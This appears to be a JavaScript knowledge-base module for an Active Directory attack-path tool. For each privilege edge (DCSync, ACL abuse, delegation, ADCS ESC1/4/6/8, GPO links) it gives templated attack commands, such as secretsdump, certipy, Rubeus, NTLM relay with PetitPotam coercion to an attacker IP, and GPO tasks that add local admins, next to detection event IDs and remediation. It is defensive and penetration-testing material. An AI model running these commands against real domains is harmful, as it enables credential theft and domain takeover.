export const EDGE_INTEL = {
  DCSync: {
    category: "ACL Abuse",
    summary: "Principal holds DS-Replication-Get-Changes and DS-Replication-Get-Changes-All on the Domain head, allowing full NTDS credential replication from any Domain Controller.",
    linuxAbuse: (s, t) => `impacket-secretsdump '${t}/${s}:<password>@<dc_ip>' -just-dc-ntlm`,
    windowsAbuse: () => `lsadump::dcsync /domain:<domain> /user:krbtgt`,
    opsec: "Generates DC replication traffic (DRSUAPI GetNCChanges). Monitor Event ID 4662 (object access on domainDNS) from non-DC IPs and Event ID 4624/4672 from unusual hosts.",
    remediation: "Remove DS-Replication-Get-Changes(-All) and Replicating Directory Changes In Filtered Set ACEs from non-DC principals."
  },
  GenericAll: {
    category: "ACL Abuse",
    summary: "Full control over the target object. Allows password reset, Shadow Credentials, SPN injection (Targeted Kerberoasting), group membership modification, or DACL overwrite.",
    linuxAbuse: (s, t) => `bloodyAD -d <domain> -u '${s}' -p '<pass>' --host <dc> add genericAll '${t}' '${s}'\n# Or set password / Shadow Credentials:\ncertipy shadow auto -u '${s}@<domain>' -p '<pass>' -account '${t}'`,
    windowsAbuse: (s, t) => `Set-DomainObject -Identity '${t}' -Set @{serviceprincipalname='http/fake'}\nAdd-DomainGroupMember -Identity '${t}' -Members '${s}'`,
    opsec: "DACL/property writes emit Event ID 5136 (Directory Service Changes) and 4662. Shadow Credentials emit 5136 on msDS-KeyCredentialLink followed by PKINIT TGT (4768).",
    remediation: "Remove GenericAll ACE or restrict scope via explicit property-level delegations on non-Tier-0 OUs."
  },
  WriteDacl: {
    category: "ACL Abuse",
    summary: "Allows modifying the target's Discretionary ACL (DACL) to grant GenericAll, DCSync, WriteProperty, or Enrollment rights to any attacker-controlled principal.",
    linuxAbuse: (s, t) => `bloodyAD -d <domain> -u '${s}' -p '<pass>' --host <dc> add genericAll '${t}' '${s}'`,
    windowsAbuse: (s, t) => `Add-DomainObjectAcl -TargetIdentity '${t}' -PrincipalIdentity '${s}' -Rights All`,
    opsec: "Generates Event ID 5136 (ntSecurityDescriptor modified) and Event ID 4670 (Permissions on an object were changed).",
    remediation: "Revoke WriteDacl permission for non-Tier-0 principals and verify AdminSDHolder inheritance."
  },
  WriteOwner: {
    category: "ACL Abuse",
    summary: "Allows taking ownership of the target object, which implicitly enables READ_CONTROL/WRITE_DAC to grant full privileges.",
    linuxAbuse: (s, t) => `bloodyAD -d <domain> -u '${s}' -p '<pass>' --host <dc> set owner '${t}' '${s}'`,
    windowsAbuse: (s, t) => `Set-DomainObjectOwner -Identity '${t}' -OwnerIdentity '${s}'`,
    opsec: "Triggers Event ID 5136 / 4670 when Owner SID changes. Immediate alert if owner changes on a Tier-0 group, GPO, or template.",
    remediation: "Restore Tier-0 owner (Domain Admins / SYSTEM) and remove WriteOwner ACE from non-privileged principals."
  },
  GenericWrite: {
    category: "ACL Abuse",
    summary: "Permits writing non-protected attributes including msDS-KeyCredentialLink (Shadow Credentials), servicePrincipalName (Targeted Kerberoast), or msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD).",
    linuxAbuse: (s, t) => `certipy shadow auto -u '${s}@<domain>' -p '<pass>' -account '${t}'\n# Or Targeted Kerberoast:\npython3 targetedKerberoast.py -d <domain> -u '${s}' -p '<pass>' --target-user '${t}'`,
    windowsAbuse: (s, t) => `Whisker.exe add /target:${t} /domain:<domain>`,
    opsec: "Event ID 5136 records attribute writes on msDS-KeyCredentialLink, servicePrincipalName, or RBCD descriptors.",
    remediation: "Remove GenericWrite ACE and audit attribute-level write permissions."
  },
  ForceChangePassword: {
    category: "ACL Abuse",
    summary: "Allows resetting the target user's password without knowing their current password, enabling immediate account takeover.",
    linuxAbuse: (s, t) => `bloodyAD -d <domain> -u '${s}' -p '<pass>' --host <dc> set password '${t}' 'TempP@ss2026!'`,
    windowsAbuse: (s, t) => `Set-DomainUserPassword -Identity '${t}' -AccountPassword (ConvertTo-SecureString 'TempP@ss2026!' -AsPlainText -Force)`,
    opsec: "Loud for active users (locks out valid user sessions) and logs Event ID 4724 (An attempt was made to reset an account's password).",
    remediation: "Remove User-Force-Change-Password extended right from non-helpdesk/non-Tier-0 principals."
  },
  AddMember: {
    category: "ACL Abuse",
    summary: "Allows adding arbitrary principals (including attacker-controlled accounts) into the target security group, inheriting all its privileges.",
    linuxAbuse: (s, t) => `bloodyAD -d <domain> -u '${s}' -p '<pass>' --host <dc> add groupMember '${t}' '${s}'`,
    windowsAbuse: (s, t) => `Add-DomainGroupMember -Identity '${t}' -Members '${s}'`,
    opsec: "Logs Event ID 4728 / 4732 / 4756 (Member added to security-enabled group) and Event ID 5136.",
    remediation: "Remove WriteProperty(member) ACE on privileged or nested Tier-0 groups."
  },
  AddKeyCredentialLink: {
    category: "ACL Abuse",
    summary: "Allows writing an X.509 public key to msDS-KeyCredentialLink to authenticate via Kerberos PKINIT (Shadow Credentials) without altering the user's password.",
    linuxAbuse: (s, t) => `certipy shadow auto -u '${s}@<domain>' -p '<pass>' -account '${t}'`,
    windowsAbuse: (s, t) => `Whisker.exe add /target:${t}`,
    opsec: "Stealthier than password reset (preserves user password), but logs Event ID 5136 on msDS-KeyCredentialLink and Event ID 4768 PKINIT auth.",
    remediation: "Remove WriteProperty(msDS-KeyCredentialLink) ACE from non-Tier-0 accounts."
  },
  WriteSPN: {
    category: "ACL Abuse",
    summary: "Allows setting a ServicePrincipalName on the target user so an attacker can request and crack a Kerberoastable TGS ticket offline.",
    linuxAbuse: (s, t) => `targetedKerberoast.py -d <domain> -u '${s}' -p '<pass>' --target-user '${t}'`,
    windowsAbuse: (s, t) => `Set-DomainObject -Identity '${t}' -Set @{serviceprincipalname='http/svc'}`,
    opsec: "Event ID 5136 (servicePrincipalName modified) + Event ID 4769 (RC4/AES TGS request).",
    remediation: "Remove WriteProperty(servicePrincipalName) ACE and enforce AES-only Kerberos + long passwords."
  },
  AllowedToDelegate: {
    category: "Delegation",
    summary: "Principal is configured for Kerberos Constrained Delegation (msDS-AllowedToDelegateTo) and can impersonate any non-protected user to the listed target SPNs via S4U2Self/S4U2Proxy.",
    linuxAbuse: (s, t) => `impacket-getST -spn 'cifs/${t}' -impersonate Administrator '<domain>/${s}:<pass>'`,
    windowsAbuse: (s, t) => `Rubeus.exe s4u /user:${s} /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/${t} /ptt`,
    opsec: "Event ID 4769 showing S4U2Proxy service ticket requests for high-privilege accounts from unexpected hosts.",
    remediation: "Remove delegation rights, mark privileged users 'Account is sensitive and cannot be delegated', or move Tier-0 accounts to Protected Users."
  },
  AllowedToAct: {
    category: "Delegation",
    summary: "Resource-Based Constrained Delegation (RBCD): controlling account is listed in the target computer's msDS-AllowedToActOnBehalfOfOtherIdentity and can request S4U service tickets to compromise it.",
    linuxAbuse: (s, t) => `impacket-getST -spn 'cifs/${t}' -impersonate Administrator '<domain>/${s}:<pass>'`,
    windowsAbuse: (s, t) => `Rubeus.exe s4u /user:${s} /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/${t} /ptt`,
    opsec: "Event ID 4769 S4U2Proxy service ticket issuance for target host.",
    remediation: "Clear msDS-AllowedToActOnBehalfOfOtherIdentity on sensitive servers and set MachineAccountQuota to 0."
  },
  ESC1: {
    category: "ADCS",
    summary: "Certificate template enables EnrolleeSuppliesSubject (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT), requires no manager approval, and permits low-privilege enrollment with Client Authentication EKU — allowing arbitrary Administrator SAN impersonation.",
    linuxAbuse: (s, t) => `certipy req -u '${s}@<domain>' -p '<pass>' -ca <ca_name> -template '${t}' -upn administrator@<domain>\ncertipy auth -pfx administrator.pfx -dc-ip <dc_ip>`,
    windowsAbuse: (s, t) => `Certify.exe request /ca:<ca_fqdn>\\<ca> /template:${t} /altname:administrator`,
    opsec: "Logs Event ID 4886 / 4887 on CA (certificate requested/issued with SAN), followed by Event ID 4768 PKINIT TGT.",
    remediation: "Disable CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT or require Manager Approval (CT_FLAG_PEND_ALL_REQUESTS)."
  },
  ESC4: {
    category: "ADCS",
    summary: "Non-Tier-0 principal has WriteDacl / WriteOwner / WriteProperty over the certificate template, allowing it to be temporarily altered into an ESC1 template.",
    linuxAbuse: (s, t) => `certipy template -u '${s}@<domain>' -p '<pass>' -template '${t}' -save-old\ncertipy req -u '${s}@<domain>' -p '<pass>' -ca <ca_name> -template '${t}' -upn administrator@<domain>`,
    windowsAbuse: () => `Modify template msPKI-Certificate-Name-Flag via AD module or StandIn, enroll as Administrator, then restore.`,
    opsec: "Triggers Event ID 5136 in Configuration Naming Context (Certificate Templates container).",
    remediation: "Remove non-Tier-0 write ACEs from Certificate Template objects."
  },
  ESC6: {
    category: "ADCS",
    summary: "Enterprise CA has EDITF_ATTRIBUTESUBJECTALTNAME2 enabled, permitting any requester with enrollment access on an auth template to specify an arbitrary SAN (Domain Admin impersonation).",
    linuxAbuse: (s, t) => `certipy req -u '${s}@<domain>' -p '<pass>' -ca '${t}' -template User -upn administrator@<domain>\ncertipy auth -pfx administrator.pfx -dc-ip <dc_ip>`,
    windowsAbuse: (s, t) => `Certify.exe request /ca:${t} /template:User /altname:administrator`,
    opsec: "CA request logs SAN attribute (4886/4887) + PKINIT TGT (4768).",
    remediation: "Disable EDITF_ATTRIBUTESUBJECTALTNAME2: certutil -config - -setreg policy\\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2"
  },
  ESC8: {
    category: "ADCS",
    summary: "CA Web Enrollment HTTP endpoint is vulnerable to NTLM relay attacks from coerced Domain Controller or privileged machine accounts.",
    linuxAbuse: (s, t) => `impacket-ntlmrelayx -t http://<ca_host>/certsrv/certfnsh.asp --adcs --template DomainController\npetitpotam.py <attacker_ip> <dc_ip>`,
    windowsAbuse: () => `Coerce DC authentication toward NTLM relay listener targeting CA /certsrv/certfnsh.asp.`,
    opsec: "Monitors SMB/RPC coercion (EFS/PrintSpooler) + Event ID 4886 certificate issued to DC machine account from relay source.",
    remediation: "Disable HTTP Web Enrollment or enforce HTTPS + Extended Protection for Authentication (EPA) on IIS."
  },
  Enroll: {
    category: "ADCS",
    summary: "Principal holds Certificate-Enrollment right on this template, permitting certificate issuance according to template flags.",
    linuxAbuse: (s, t) => `certipy req -u '${s}@<domain>' -p '<pass>' -ca <ca_name> -template '${t}'`,
    windowsAbuse: (s, t) => `Certify.exe request /ca:<ca> /template:${t}`,
    opsec: "Standard CA issuance events 4886/4887.",
    remediation: "Restrict Certificate-Enrollment ACE to required security groups only."
  },
  MemberOf: {
    category: "Membership",
    summary: "Security group membership inheritance. All ACLs, privileges, and Tier-0 rights held by the target group flow directly to the source principal.",
    linuxAbuse: (s, t) => `# Effective privilege inherited via membership: ${s} -> ${t}`,
    windowsAbuse: () => `Get-DomainGroupMember -Identity '<target_group>' -Recurse`,
    opsec: "No active exploitation required; privileges are already inherited at logon.",
    remediation: "Apply least-privilege group scoping and audit nested Tier-0 memberships."
  },
  GPLink: {
    category: "Group Policy",
    summary: "GPO is linked to the target OU/Domain. Compromising the GPO allows deploying immediate Scheduled Tasks, Startup scripts, or Restricted Groups onto all linked objects.",
    linuxAbuse: (s, t) => `pygpoabuse.py '<domain>/<user>:<pass>' -gpo-id '<gpo_guid>' -powershell`,
    windowsAbuse: () => `SharpGPOAbuse.exe --AddComputerTask --TaskName Update --Author NT\\SYSTEM --Command cmd.exe --Arguments "/c net localgroup administrators user /add" --GPOName "<gpo>"`,
    opsec: "Updates GPO GPT.ini version in SYSVOL & AD gPCFunctionalityVersion (Event ID 5136) followed by Group Policy refresh on targets.",
    remediation: "Restrict GPO Edit/WriteDacl permissions strictly to Tier-0 administrators."
  },
  Contains: {
    category: "Group Policy",
    summary: "Organizational Unit container contains the child account or computer, causing linked GPOs on the OU to apply to it.",
    linuxAbuse: () => `# Organizational containment determines GPO scope.`,
    windowsAbuse: () => `Get-DomainOU -SearchBase '<ou_dn>'`,
    opsec: "Passive Active Directory topology.",
    remediation: "Ensure Tier-0 assets reside in protected OUs governed only by hardened Tier-0 GPOs."
  }
};

export function getEdgeIntel(kind, srcName = "<source>", tgtName = "<target>", proof = "", poc = "", remediation = "") {
  const base = EDGE_INTEL[kind] || {
    category: "Attack Relationship",
    summary: proof || `${kind} privilege relationship allowing progression from ${srcName} toward ${tgtName}.`,
    linuxAbuse: () => poc || `# Exploit ${kind} from ${srcName} targeting ${tgtName}`,
    windowsAbuse: () => `Inspect ${kind} permissions on '${tgtName}' via PowerView / AD module.`,
    opsec: "Monitor Active Directory ACL/attribute modifications (4662, 5136) and anomalous Kerberos service requests (4768, 4769).",
    remediation: remediation || `Remove or restrict the ${kind} relationship from ${srcName} to ${tgtName}.`
  };
  return {
    category: base.category,
    summary: proof ? `${base.summary}\n\nEvidence: ${proof}` : base.summary,
    linuxAbuse: poc && !EDGE_INTEL[kind] ? poc : base.linuxAbuse(srcName, tgtName) + (poc && EDGE_INTEL[kind] ? `\n\n# Scan PoC:\n${poc}` : ""),
    windowsAbuse: base.windowsAbuse(srcName, tgtName),
    opsec: base.opsec,
    remediation: remediation || base.remediation
  };
}
